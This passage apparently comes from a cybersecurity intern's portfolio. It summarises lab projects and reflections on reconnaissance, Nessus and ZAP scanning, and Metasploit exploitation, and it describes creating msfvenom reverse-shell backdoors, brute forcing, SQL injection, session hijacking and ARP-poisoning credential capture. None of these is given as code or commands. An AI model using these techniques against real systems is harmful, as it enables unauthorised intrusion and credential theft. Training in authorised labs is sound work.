- 🌐 **Scope:** bWAPP vulnerable lab
- 👩‍💻 **My Role:** Intercepted request, crafted malicious link, executed attack

**✅ Outcome:**

- Successfully changed user password without authentication

**💡 Skills:** Burp Suite, CSRF exploitation, attack simulation

---

# **🔹 Project 4 — Information Gathering (Whois & DNS)**

- 🎯 **Goal:** Perform footprinting
- 🌐 **Scope:** creativeitinstitute.com
- 👩‍💻 **My Role:** Extracted domain & DNS details

**✅ Outcome:**

- Identified registrar (GoDaddy)
- Extracted nameservers & MX records

**💡 Skills:** Footprinting, reconnaissance

---

## **🔹 Project 5 — Web Crawling (Metasploit)**

- 🎯 **Goal:** Discover hidden endpoints
- 🧪 **Scope:** Metasploitable 2

**⚠️ Outcome:**

- No results due to closed port (learning case)

**💡 Skills:** Tool usage, troubleshooting

---

# **📅 Week – 10 (Final Week) (07.05.26 – 10.05.26)**

---

## **🛠️ Skills and Tools**

---

### **🔹 Technical Skills Practiced**

- 🧠 OS Fingerprinting (Unicornscan)
- 🛡️ Vulnerability Scanning (Nessus)
- 🧬 Malware Analysis (VirusTotal - Static)
- 💣 Payload Creation & Exploitation (Metasploit, msfvenom)
- 🌍 Advanced Network Scanning
- 🔐 Security Concepts (CIA Triad, Kill Chain, CVSS)

### **🔧 Tools Used (with Purpose)**

---

- 🛰️ **Unicornscan** — OS fingerprinting
- 🛡️ **Nessus** — Professional vulnerability scanning
- 🧪 **VirusTotal** — Static malware analysis
- 💣 **msfvenom** — Payload creation
- ⚡ **Metasploit** — Exploitation & backdoor handling
- 🌐 **Nmap** — Advanced scanning

### **📚 Methodologies / References**

---

- 🎯 Cyber Kill Chain Model
- 🔐 CIA Triad (Confidentiality, Integrity, Availability)
- 📊 CVSS (Vulnerability Scoring System)
- 🕶️ Black Box Testing

---

## **📂 Project Summary**

## **🔹 Project 1 — Vulnerability Scanning (Nessus)**

- 🎯 **Goal:** Identify system vulnerabilities
- 🧪 **Scope:** Metasploitable 2

**✅ Outcome:**

- Detected multiple critical vulnerabilities

**💡 Skills:** Professional scanning tools

---

## **🔹 Project 2 — Static Malware Analysis**

- 🎯 **Goal:** Analyze malware safely

**⚙️ Process:**

- Created payload using msfvenom
- Uploaded to VirusTotal

**✅ Outcome:**

- Observed file behavior, metadata & detection

**💡 Skills:** Malware basics, threat analysis

---

## **🔹 Project 3 — Backdoor Creation (Windows & Linux)**

- 🎯 **Goal:** Gain remote access using payload

**🛠️ Tools:** Metasploit + msfvenom

**✅ Outcome:**

- Created reverse shell payload
- Established connection via port 4444

**💡 Skills:** Exploitation, payload handling

---

## **🔹 Project 4 — OWASP ZAP Scan**

- 🎯 **Target:** testphp.vulnweb.com

**✅ Outcome:**

- Identified multiple vulnerabilities
- Improved reporting skills

---

## **🔹 Project 5 — Final Mock Test (NSDA Preparation)**

- 📝 Completed MCQ + Written + Viva
- 📊 **Score:** 22/30

**📚 Topics Covered:**

- Network Security
- Malware
- Scanning Techniques
- Enumeration
- Security Concepts

---

## **🧠 Final Reflection**

### **🚀 What I Improved the Most**

- Practical penetration testing skills
- Confidence in using cybersecurity tools
- Understanding real-world attack techniques

---

### **🏆  Achievements**

- Successfully performed attack simulations (XSS, CSRF, brute-force)
- Completed full vulnerability assessment workflow
- Strong performance in final mock test

---

### **🔄 What I Would Do Differently**

- Start advanced exploitation earlier
- Focus more on reporting & documentation

---

### **💬 Feedback I Received**

- 👍 Strong understanding of tools & concepts
- 🔥 Good hands-on performance
- 📈 Need more real-world practice

## **Next Steps (Learning Plan) 🚀**

### **Certifications & Learning 📚**

- SOC Analyst Certification (in progress)
- CCNA (Networking specialization)
- MTCNA (MikroTik Certified Network Associate)

### **Portfolio Development 💼**

- Upload lab reports & journal on GitHub
- Document real-world scenarios and writeups
- Build a professional cybersecurity portfolio

### **Habits to Continue 🔥**

- Daily practice (labs + tools)
- Weekly GitHub updates
- Continuous learning & self-improvement

# 🔐 Cybersecurity Internship Summary

During my cybersecurity internship, I gained hands-on experience in multiple domains including **OSINT, network scanning, vulnerability assessment, and exploitation techniques**. This journey helped me build a strong practical foundation in ethical hacking and penetration testing.

### 🔍 Information Gathering (OSINT)

I worked with various tools and techniques to collect and analyze target data:

- IP range, netblock, and subnet analysis (ARIN, RADB, CIDR tools)
- BGP, AS path, and prefix lookup (BGPView, bgp.he.net)
- DNS enumeration (A, AAAA, MX, TXT, NS, CNAME, SOA, SRV, PTR, CAA, HINFO)
- Subdomain enumeration using tools like **Amass, Sublist3r, Subfinder, Assetfinder**
- Geolocation tracking using **MaxMind, IPinfo, ipapi, iplocation**
- Social media and email reconnaissance using **Holehe, Sherlock, IntelX**
- Google Dorking techniques for advanced search and data discovery

### 🌐 Network Scanning & Enumeration

I performed extensive network scanning using:

- **Nmap** (host discovery, port scanning, service detection, OS fingerprinting)
- Advanced scans like TCP SYN, ACK, NULL, FIN, XMAS, UDP scans
- Timing optimization and stealth scanning techniques
- **Unicornscan** for fast and detailed scanning
- Banner grabbing and HTTP header analysis

### 🛠️ Vulnerability Assessment

- Identified vulnerabilities using **OWASP ZAP**
- Analyzed common web vulnerabilities such as **SQL Injection, XSS**
- Conducted SSL/TLS analysis and cipher enumeration
- Studied real-world CVEs across multiple services (FTP, SMB, HTTP, DNS, etc.)

### 💥 Exploitation & Post-Exploitation

- Used **Metasploit Framework** (Exploits, Payloads, Auxiliary, Post modules)
- Exploited vulnerable services (e.g., vsftpd backdoor, Samba, UnrealIRCd)
- Gained system access and performed privilege escalation
- Worked with reverse shells and Meterpreter sessions

### 🔑 Password Attacks & Wordlists

- Created custom wordlists using **Crunch**
- Performed brute-force attacks using **Hydra** (FTP, SSH, HTTP login panels)

### 🐍 Malware & Backdoor Creation

- Generated payloads using **msfvenom**
- Delivered payloads via local HTTP server
- Established reverse connections and controlled systems remotely

### 🌍 Web Application Security

- Performed manual and automated **SQL Injection** using **sqlmap**
- Executed XSS payloads and session hijacking techniques
- Analyzed HTTP response codes and web application behavior

### 🕵️ Sniffing & MITM Attacks

- Conducted ARP poisoning using **Ettercap & Bettercap**
- Captured credentials over insecure protocols (Telnet, FTP, HTTP)

### 📊 Additional Skills

- Whois and DNS intelligence gathering
- Web crawling using Metasploit
- Vulnerability scanning using **Nessus**
- Malware analysis using **VirusTotal**

---

## 🚀 Outcome

This internship significantly improved my:

- Practical ethical hacking skills
- Problem-solving and analytical thinking
- Understanding of real-world cyber threats and defenses

I am now more confident in performing **penetration testing, vulnerability assessment, and security analysis**, and I am continuously working to advance my skills in cybersecurity.

Over the past **3 months**, this internship has been a transformative journey where I progressed from foundational concepts to practical cybersecurity implementation.

## **What I Learned (Start → End) 📚**

### **At the Beginning 🟢**

- Basic understanding of cybersecurity concepts
- Introduction to networking (IP, ports, protocols)
- Initial exposure to tools like Kali Linux
- Limited hands-on experience

### **During the Journey 🟡**

- Performed network scanning using **Nmap**
- Learned vulnerability detection using **OWASP ZAP**
- Practiced brute-force attacks using **Hydra**
- Understood web attacks like **XSS and CSRF**
- Explored **Metasploit Framework** for exploitation
- Conducted **DNS & Whois enumeration**
- Gained experience in **Burp Suite and interception techniques**

### **At the End 🔴**

- Able to perform **complete basic penetration testing workflow**
    - Reconnaissance → Scanning → Exploitation → Analysis
- Comfortable working with multiple security tools
- Improved understanding of **real-world vulnerabilities and risks**
- Capable of writing structured **security reports and findings**

---

## **What I Improved 🚀**

- Practical ethical hacking skills
- Problem-solving and analytical thinking
- Confidence in using cybersecurity tools
- Understanding of attack & defense techniques
- Professional documentation and reporting

---

## **My Biggest Achievements 🏆**

- Successfully completed **Cybersecurity Internship Program**
- NSDA Penetration Testing  (Level 4) assessment in Cybersecurity
- Achieved strong performance in **NSDA Mock test**
- Built a solid foundation in **ethical hacking & security testing**
- Earned **CEH (Certified Ethical Hacker) Certification 🎓**
- Preparing for **SOC Analyst, CCNA & MTCNA Certifications 📡**

---

## **My Qualifications 🎓**

- ✅ **CEH (Certified Ethical Hacker)**
- ✅NSDA Level-4 penetration Testing certification
- ✅CCNA (Cisco Certified Network Associate)
- ⏳ Preparing for:
    - SOC Analyst Certification
    - MTCNA (MikroTik Certified Network Associate)

---

## **Final Outcome 💼**

This internship helped me build a **strong foundation in cybersecurity**, combining both **theoretical knowledge and hands-on practical skills**. I am now more confident in pursuing roles in **ethical hacking, SOC analysis, and network security**.

---
